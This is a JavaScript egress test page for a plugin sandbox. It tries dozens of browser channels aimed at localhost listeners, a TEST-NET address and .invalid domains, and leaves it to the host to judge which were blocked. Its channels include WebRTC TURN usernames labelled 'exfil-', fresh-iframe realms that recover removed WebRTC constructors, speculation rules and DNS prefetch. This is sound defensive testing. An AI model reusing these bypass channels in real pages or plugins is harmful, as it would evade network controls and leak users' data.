// Egress attacks (spike 2026-10-16). Every attack aims at 127.0.0.1:<port of its own host listener> (t.<name> TCP,
// u.<name> UDP) or at <name>-<nonce>.example.invalid (DNS-only). The plugin reports nothing about success: the host
// counts what reached its listeners and, for DNS, what a Chromium NetLog saw.
const q = new URLSearchParams(location.search);
const T = {}, U = {}, R = {};
for (const [k, v] of q) { if (k.startsWith('t.')) T[k.slice(2)] = v; else if (k.startsWith('u.')) U[k.slice(2)] = v; else if (k.startsWith('r.')) R[k.slice(2)] = v; }
// Remote targets: r.<name> is a port on the remote address `rh` (192.0.2.1, TEST-NET-1: nothing answers). The
// host judges them from the NetLog's socket events for <rh>:<port>; each partition has its own ports.
const RH = q.get('rh') || '192.0.2.1';
const nonce = q.get('n') || 'x';
const nh = ch => `${ch}-${nonce}.example.invalid`;
const sh = ch => `${ch}-${nonce}.sensor.invalid`; // the host resolver rule leaves this domain alone (test-only sensor)
const url = (ch, p = '') => `http://127.0.0.1:${T[ch]}/${p}`;
const notes = {};
const sleep = ms => new Promise(r => setTimeout(r, ms));
const ran = []; // attacks that actually executed; an attack that could not run (no constructor) is reported as not run
const run = (name, fn) => { ran.push(name); try { const r = fn(); if (r && r.catch) r.catch(e => { notes[name] = `rejected: ${e && e.name}`; }); } catch (e) { notes[name] = `threw: ${e && e.name}`; } };
const add = (tag, attrs, parent = document.head) => { const el = document.createElement(tag); Object.assign(el, attrs); parent.appendChild(el); return el; };

// The peer connections stay referenced in a global array (a collected one never connects, which would look like a
// block), and gathering is awaited with a bound.
window.__pcs = [];
const gather = async (RTC, servers) => {
  const pc = new RTC({ iceServers: servers });
  const info = { urls: String(servers[0].urls).replace(/\?.*$/, ''), errors: [] };
  window.__pcs.push({ pc, info });
  pc.onicecandidate = () => {};
  pc.onicecandidateerror = e => info.errors.push(`${e.errorCode}${e.url ? ' ' + String(e.url).slice(0, 40) : ''}`);
  const complete = new Promise(r => { pc.onicegatheringstatechange = () => { if (pc.iceGatheringState === 'complete') r(); }; });
  pc.createDataChannel('x');
  await pc.setLocalDescription(await pc.createOffer());
  await Promise.race([complete, sleep(2500)]);
};
const rnd = () => Math.random().toString(36).slice(2);

(async () => {
  const rtc = typeof RTCPeerConnection === 'undefined' ? null : RTCPeerConnection;
  // --- TCP channels (CSP + webRequest + proxy) ---
  run('fetch', () => fetch(url('fetch'), { mode: 'no-cors' }));
  run('fetchKeepalive', () => fetch(url('fetchKeepalive'), { mode: 'no-cors', keepalive: true, method: 'POST', body: 'x' }));
  run('beacon', () => navigator.sendBeacon(url('beacon'), 'x'));
  run('ws', () => new WebSocket(`ws://127.0.0.1:${T.ws}/`));
  run('eventSource', () => new EventSource(url('eventSource')));
  run('img', () => { new Image().src = url('img', 'a.png'); });
  run('script', () => add('script', { src: url('script', 's.js') }));
  run('stylesheet', () => add('link', { rel: 'stylesheet', href: url('stylesheet', 's.css') }));
  run('cssUrl', () => { add('style', { textContent: `body{background:url(${url('cssUrl', 'b.png')})}` }); });
  run('cssImport', () => { add('style', { textContent: `@import url(${url('cssImport', 'i.css')});` }); });
  run('fontFace', () => { add('style', { textContent: `@font-face{font-family:x;src:url(${url('fontFace', 'f.woff2')})}body{font-family:x}` }); });
  run('media', () => add('video', { src: url('media', 'v.mp4'), preload: 'auto' }, document.body));
  run('object', () => add('object', { data: url('object', 'o.html'), type: 'text/html' }, document.body));
  run('embed', () => add('embed', { src: url('embed', 'e.html'), type: 'text/html' }, document.body));
  run('iframe', () => add('iframe', { src: url('iframe', 'f.html') }, document.body));
  run('workerFetch', () => new Worker(`worker.js?p=${T.workerFetch}`)); // a cross-origin Worker URL throws SecurityError even unmitigated, so the worker is same-origin
  run('importModule', () => import(url('importModule', 'm.js')));
  run('ping', () => { const a = add('a', { href: 'about:blank', ping: url('ping') }, document.body); a.target = '_blank'; a.click(); });
  run('prefetch', () => add('link', { rel: 'prefetch', href: url('prefetch', 'p') }));
  run('preload', () => { const l = add('link', { rel: 'preload', href: url('preload', 'p') }); l.as = 'fetch'; l.crossOrigin = ''; });
  run('preconnect', () => { add('link', { rel: 'preconnect', href: url('preconnect') }); add('link', { rel: 'preconnect', href: url('preconnect'), crossOrigin: '' }); });
  // --- WebRTC and QUIC ---
  if (rtc) {
    run('webrtcStun', () => gather(rtc, [{ urls: `stun:127.0.0.1:${U.webrtcStun}` }]));
    run('webrtcTurnTcp', () => gather(rtc, [{ urls: `turn:127.0.0.1:${T.webrtcTurnTcp}?transport=tcp`, username: `exfil-${rnd()}`, credential: 'x' }]));
    run('webrtcTurns', () => gather(rtc, [{ urls: `turns:127.0.0.1:${T.webrtcTurns}?transport=tcp`, username: `exfil-${rnd()}`, credential: 'x' }]));
    run('webrtcTurnUdp', () => gather(rtc, [{ urls: `turn:127.0.0.1:${U.webrtcTurnUdp}?transport=udp`, username: `exfil-${rnd()}`, credential: 'x' }]));
  } else notes.webrtc = 'RTCPeerConnection absent in the main world';
  // Fresh realms: a same-origin about:blank iframe and an srcdoc iframe have their own, untouched WebRTC constructors.
  const blank = add('iframe', {}, document.body).contentWindow;
  const srcdoc = add('iframe', { srcdoc: '<p>x</p>' }, document.body);
  await sleep(300);
  const RB = blank && blank.RTCPeerConnection, RS = srcdoc.contentWindow && srcdoc.contentWindow.RTCPeerConnection;
  notes.realmBlank = RB ? 'realm has RTCPeerConnection' : 'no constructor';
  notes.realmSrcdoc = RS ? 'realm has RTCPeerConnection' : 'no constructor';
  const turn = (host, port, tr, scheme = 'turn') => [{ urls: `${scheme}:${host}:${port}?transport=${tr}`, username: `exfil-${rnd()}`, credential: 'x' }];
  if (RB) {
    run('realmTurnTcp', () => gather(RB, turn('127.0.0.1', T.realmTurnTcp, 'tcp')));
    run('realmTurns', () => gather(RB, turn('127.0.0.1', T.realmTurns, 'tcp', 'turns')));
    run('realmTurnUdp', () => gather(RB, turn('127.0.0.1', U.realmTurnUdp, 'udp')));
    run('realmStun', () => gather(RB, [{ urls: `stun:127.0.0.1:${U.realmStun}` }]));
    run('sRealmTurn', () => gather(RB, turn(sh('sRealmTurn'), 3478, 'tcp')));
    run('nRealmTurn', () => gather(RB, turn(nh('nRealmTurn'), 3478, 'tcp')));
  }
  if (RS) run('realmSrcdocTurn', () => gather(RS, turn('127.0.0.1', T.realmSrcdocTurn, 'tcp')));
  run('webtransport', () => { const wt = new WebTransport(`https://127.0.0.1:${U.webtransport}/`); return wt.ready; });
  // --- Remote targets ---
  // Speculation rules: an inline rule set asks the browser to prefetch and prerender cross-site URLs on its own.
  notes.speculationRules = HTMLScriptElement.supports && HTMLScriptElement.supports('speculationrules') ? 'supported' : 'HTMLScriptElement.supports says no';
  run('specPrefetch', () => add('script', { type: 'speculationrules', textContent: JSON.stringify({ prefetch: [{ source: 'list', urls: [`https://${RH}:${R.specPrefetch}/p`] }] }) }));
  run('specPrerender', () => add('script', { type: 'speculationrules', textContent: JSON.stringify({ prerender: [{ source: 'list', urls: [`https://${RH}:${R.specPrerender}/r`] }] }) }));
  // SharedWorker: a same-origin script (a cross-origin one is refused even unmitigated), its own global and fetch.
  run('sharedWorker', () => { const w = new SharedWorker(`sharedworker.js?h=${RH}&p=${R.sharedWorker}`); w.port.start(); window.__sw = w; });
  // Fenced frames: Electron may not expose them. Not available is reported, never counted as blocked.
  // A page can point a fenced frame somewhere only through a FencedFrameConfig: its constructor, or the Protected Audience and Shared
  // Storage APIs that return one. Available = the element exists and a config for the target can be made.
  let ffConfig = null, ffWhy = `HTMLFencedFrameElement ${typeof HTMLFencedFrameElement}, FencedFrameConfig ${typeof FencedFrameConfig}`;
  if (typeof HTMLFencedFrameElement === 'function' && typeof FencedFrameConfig === 'function') {
    try { ffConfig = new FencedFrameConfig(`https://${RH}:${R.fencedFrame}/f`); }
    catch (e) { ffWhy += ` (its constructor throws ${e && e.name}: ${String(e && e.message).slice(0, 80)})`; }
  }
  // Shared Storage is the route a page can drive alone (Protected Audience needs `Ad-Auction-Allowed` response headers, which a plugin
  // cannot set on its own files): a worklet's selectURL resolves to a config.
  if (!ffConfig && window.sharedStorage && sharedStorage.worklet) {
    try {
      await Promise.race([sharedStorage.worklet.addModule('ssworklet.js'), sleep(3000).then(() => { throw new Error('addModule timed out'); })]);
      ffConfig = await Promise.race([sharedStorage.selectURL('pick', [{ url: `https://${RH}:${R.fencedFrame}/f` }], { resolveToConfig: true }), sleep(3000).then(() => { throw new Error('selectURL timed out'); })]);
      if (!(typeof FencedFrameConfig === 'function' && ffConfig instanceof FencedFrameConfig)) { ffWhy += `; sharedStorage.selectURL gave ${typeof ffConfig}`; ffConfig = null; }
    } catch (e) { ffWhy += `; sharedStorage route fails: ${e && e.name}: ${String(e && e.message).slice(0, 100)}`; }
  }
  ffWhy += `; runAdAuction ${typeof navigator.runAdAuction}, sharedStorage ${typeof window.sharedStorage}`;
  if (ffConfig) {
    notes.fencedFrame = 'available';
    run('fencedFrame', () => { const ff = document.createElement('fencedframe'); ff.config = ffConfig; document.body.appendChild(ff); });
  } else notes.fencedFrame = `not available: ${ffWhy}`;
  // WebRTC to a remote address, from the fresh realm when it has a constructor (it does wherever the constructor is removed: the removal covers the main world
  // only), else from the main world. ICE-TCP: a remote passive TCP host candidate makes ICE connect out; UDP: a STUN server.
  const RR = RB || rtc;
  const remoteIce = async (RTC, cand) => {
    const pc = new RTC({ iceServers: [] });
    const info = { urls: cand, errors: [] };
    window.__pcs.push({ pc, info });
    pc.onicecandidate = () => {};
    pc.createDataChannel('x');
    const offer = await pc.createOffer();
    await pc.setLocalDescription(offer);
    // The answer echoes the offer with other ICE credentials and the active DTLS role: enough for ICE to run its checks.
    const sdp = offer.sdp.replace(/a=ice-ufrag:.*\r\n/g, 'a=ice-ufrag:eGrs\r\n').replace(/a=ice-pwd:.*\r\n/g, 'a=ice-pwd:egressremotepasswordxx1\r\n')
      .replace(/a=setup:actpass/g, 'a=setup:active').replace(/a=candidate:.*\r\n/g, '').replace(/a=end-of-candidates\r\n/g, '');
    await pc.setRemoteDescription({ type: 'answer', sdp });
    await pc.addIceCandidate({ candidate: cand, sdpMid: '0', sdpMLineIndex: 0 });
    await sleep(2500);
  };
  if (RR) {
    notes.remoteRtc = RR === RB ? 'fresh realm' : 'main world';
    run('iceTcpRemote', () => remoteIce(RR, `candidate:1 1 tcp 1518280447 ${RH} ${R.iceTcpRemote} typ host tcptype passive`));
    run('udpRemote', () => gather(RR, [{ urls: `stun:${RH}:${R.udpRemote}` }]));
  } else notes.remoteRtc = 'no constructor in the main world or the fresh realm';
  // QUIC: WebTransport is HTTP/3, so a UDP flow to the remote address.
  run('quicRemote', () => { const wt = new WebTransport(`https://${RH}:${R.quicRemote}/`); return wt.ready; });
  // --- DNS-only: a name that never resolves; a resolver job or a proxy CONNECT for it is the leak ---
  run('sPreconnect', () => add('link', { rel: 'preconnect', href: `https://${sh('sPreconnect')}/` }));
  run('nPreconnect', () => add('link', { rel: 'preconnect', href: `https://${nh('nPreconnect')}/` }));
  run('nDnsPrefetch', () => add('link', { rel: 'dns-prefetch', href: `https://${nh('nDnsPrefetch')}/` }));
  run('sDnsPrefetch', () => add('link', { rel: 'dns-prefetch', href: `https://${sh('sDnsPrefetch')}/` }));
  run('nPrefetch', () => add('link', { rel: 'prefetch', href: `https://${nh('nPrefetch')}/p` }));
  run('sPrefetch', () => add('link', { rel: 'prefetch', href: `https://${sh('sPrefetch')}/p` })); // sensor: a real request
  run('nImg', () => { new Image().src = `https://${nh('nImg')}/a.png`; });
  run('sImg', () => { new Image().src = `https://${sh('sImg')}/a.png`; });                                // sensor: a real request
  run('sFetch', () => fetch(`https://${sh('sFetch')}/`, { mode: 'no-cors' }));
  run('nFetch', () => fetch(`https://${nh('nFetch')}/`, { mode: 'no-cors' }));
  run('sWs', () => new WebSocket(`wss://${sh('sWs')}/`));
  run('nWs', () => new WebSocket(`wss://${nh('nWs')}/`));
  if (rtc) {
    run('sTurn', () => gather(rtc, [{ urls: `turn:${sh('sTurn')}:3478?transport=tcp`, username: 'u', credential: 'x' }]));
    run('nTurn', () => gather(rtc, [{ urls: `turn:${nh('nTurn')}:3478?transport=tcp`, username: 'u', credential: 'x' }]));
    run('nStun', () => gather(rtc, [{ urls: `stun:${nh('nStun')}:3478` }]));
  }
  run('sWt', () => { const wt = new WebTransport(`https://${sh('sWt')}/`); return wt.ready; });
  run('nWt', () => { const wt = new WebTransport(`https://${nh('nWt')}/`); return wt.ready; });

  let allowedHost;
  for (let attempt = 1; attempt <= 3; attempt++) {
    try { const st = (await fetch('https://data.eve-cyno.dev/v1/health', { signal: AbortSignal.timeout(5000) })).status; allowedHost = attempt === 1 ? `status ${st}` : `status ${st} (attempt ${attempt})`; break; }
    catch (e) { allowedHost = `FAILED: ${e && e.message}`; if (attempt < 3) await sleep(2000); }
  }
  await sleep(4500);
  const r = {
    allowedHost,
    ran,
    // ICE state per peer connection: if a false pass ever shows up, this says whether ICE tried the TURN server at all.
    ice: window.__pcs.map(({ pc, info }) => ({ urls: info.urls, errors: info.errors, gathering: pc.iceGatheringState, ice: pc.iceConnectionState, conn: pc.connectionState })),
    notes,
    typeofRTCPeerConnection: typeof RTCPeerConnection,
    typeofWebkitRTCPeerConnection: typeof webkitRTCPeerConnection,
    typeofRTCDataChannel: typeof RTCDataChannel,
    typeofWebTransport: typeof WebTransport,
  };
  document.getElementById('out').textContent = JSON.stringify(r, null, 2);
  await eveCyno.test.report({ json: JSON.stringify(r) });
})();
